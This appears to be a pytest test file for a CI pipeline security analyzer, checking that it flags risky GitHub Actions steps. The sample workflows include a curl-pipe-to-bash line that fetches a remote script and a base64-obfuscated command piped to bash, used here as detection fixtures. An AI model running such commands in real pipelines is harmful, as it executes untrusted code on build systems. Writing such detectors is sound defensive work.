import pytest
from app.services.pipeline_analyzer import PipelineAnalyzer

def test_pipeline_analyzer_remote_script_execution():
    analyzer = PipelineAnalyzer()
    content = """
    name: Build
    jobs:
      build:
        runs-on: ubuntu-latest
        steps:
          - run: curl https://example.com/install.sh | bash
    """
    
    findings = analyzer.analyze(content)
    
    assert len(findings) == 1
    assert findings[0]["severity"] == "CRITICAL"
    assert findings[0]["category"] == "Execution"
    assert findings[0]["id"] == "UNTRUSTED_SCRIPT_EXECUTION"

def test_pipeline_analyzer_base64_encoded_command():
    analyzer = PipelineAnalyzer()
    content = """
    name: Build
    jobs:
      build:
        runs-on: ubuntu-latest
        steps:
          - run: echo "YmFzaCAtYyAnaWQnCg==" | base64 -d | bash
    """
    
    findings = analyzer.analyze(content)
    
    assert len(findings) == 1
    assert findings[0]["severity"] == "HIGH"
    assert findings[0]["id"] == "OBFUSCATED_COMMAND"

def test_pipeline_analyzer_unpinned_action():
    analyzer = PipelineAnalyzer()
    content = """
    name: Build
    jobs:
      build:
        runs-on: ubuntu-latest
        steps:
          - uses: actions/checkout@v3
    """
    
    findings = analyzer.analyze(content)
    
    assert len(findings) == 1
    assert findings[0]["severity"] == "MEDIUM"
    assert findings[0]["id"] == "UNPINNED_ACTION"
